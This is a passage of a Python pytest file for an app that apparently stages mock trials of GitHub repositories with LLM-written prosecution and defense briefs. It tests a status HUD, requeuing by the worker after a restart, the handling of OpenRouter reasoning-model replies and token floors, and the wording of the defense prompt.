    assert client.get(f"/api/cases/{case_id}").json()["github_archived"] is True


def test_hud_includes_queue_and_ollama(client):
    case_id = client.post("/api/docket", json={"repo_url": "octocat/left-pad"}).json()["case_ids"][0]
    wait_for(client, case_id)
    hud = client.get("/api/hud").json()
    assert hud["total_cost_usd"] == 0.0
    assert hud["cases_total"] == 1
    assert hud["queue"]["worker_alive"] is True and hud["queue"]["pending"] == 0
    assert hud["ollama"]["ollama_ok"] is True
    assert hud["system1"]["engine"] == "deterministic_local"
    assert "openrouter" in hud["connectors"] and "ollama" in hud["connectors"]


# --------------------------------------------------------------------------- #
# Worker recovery
# --------------------------------------------------------------------------- #
def test_worker_recovery_requeues_queued_and_marks_running_interrupted():
    queued = trial.store.create(trial.new_case_record("octocat/a", case_id="GC-20261128-00000a"))
    running = trial.store.create(trial.new_case_record("octocat/b", case_id="GC-20261128-00000b"))
    trial.store.update(running["case_id"], status="running")
    trial.store.reset()  # simulate a restart: state comes back from disk

    async def scenario() -> list[str]:
        w = worker.CourtWorker()
        w.recover()
        jobs = []
        while not w.queue.empty():
            jobs.append(w.queue.get_nowait().case_id)
        return jobs

    assert run(scenario()) == [queued["case_id"]]
    interrupted = trial.store.get(running["case_id"])
    assert interrupted["status"] == "error"
    assert interrupted["error"] == "interrupted by restart"
    assert interrupted["events"][-1]["type"] == "ERROR"


# --------------------------------------------------------------------------- #
# OpenRouter reasoning models and prompt wording
# --------------------------------------------------------------------------- #
class _ReasoningOnlyOpenRouter:
    """Returns empty content with chain-of-thought in the reasoning fields."""

    def __init__(self, content: Any = ""):
        self.content = content
        self.payloads: list[dict[str, Any]] = []

    async def __call__(self, connector: str, path: str, method: str = "GET", **kwargs: Any) -> Any:
        self.payloads.append(kwargs["json"])
        return {"model": "fake/reasoner", "choices": [{"message": {
            "content": self.content,
            "reasoning": "We need to write prosecution brief...",
            "reasoning_content": "We need to write prosecution brief...",
        }}]}


@pytest.mark.parametrize("content", ["", "   \n", None])
def test_openrouter_never_falls_back_to_reasoning(monkeypatch, content):
    monkeypatch.setattr(brain, "gateway_call", _ReasoningOnlyOpenRouter(content))
    with pytest.raises(brain.LLMUnavailable):
        run(brain.openrouter_chat([{"role": "user", "content": "hi"}], max_tokens=160))


def test_brief_with_reasoning_only_reply_never_renders_chain_of_thought(monkeypatch, ollama):
    monkeypatch.setattr(brain, "gateway_call", _ReasoningOnlyOpenRouter(""))
    result = run(brain.prosecute(make_case(), {"tags": []}))
    assert "We need to write" not in result.text
    assert not result.engine.startswith("openrouter")


@pytest.mark.parametrize("requested", [80, 160, 450, 700])
def test_openrouter_request_has_token_floor_and_low_excluded_reasoning(monkeypatch, requested):
    fake = _ReasoningOnlyOpenRouter("Final answer (Exhibit G1).")
    monkeypatch.setattr(brain, "gateway_call", fake)
    result = run(brain.openrouter_chat([{"role": "user", "content": "hi"}], max_tokens=requested))
    assert result.text == "Final answer (Exhibit G1)."
    payload = fake.payloads[0]
    assert payload["max_tokens"] >= 2048
    assert payload["reasoning"] == {"effort": "low", "exclude": True}


def test_uncle_openrouter_request_gets_token_floor(monkeypatch, ollama):
    fake = FakeOpenRouter()
    monkeypatch.setattr(brain, "gateway_call", fake)
    captured: dict[str, Any] = {}
    real = brain.openrouter_chat

    async def spy(messages, **kw):
        result = await real(messages, **kw)
        captured.update(fake.calls[-1]["json"])
        return result

    monkeypatch.setattr(brain, "openrouter_chat", spy)
    run(brain.generate_text("sys", "user", case=make_case(), fallback=lambda: "x", max_tokens=160))
    assert captured["max_tokens"] >= 2048
    assert captured["reasoning"] == {"effort": "low", "exclude": True}


def test_openrouter_timeout_default_is_35s(monkeypatch):
    monkeypatch.delenv("GOBBLE_OPENROUTER_TIMEOUT_S", raising=False)
    assert brain.openrouter_timeout_s() == 35.0


def test_defense_prompt_asks_for_defense_brief():
    source = inspect.getsource(brain.defend) + brain.DEFENSE_SYSTEM
    assert "Write the prosecution brief" not in source
    assert "Write the defense brief." in inspect.getsource(brain.defend)
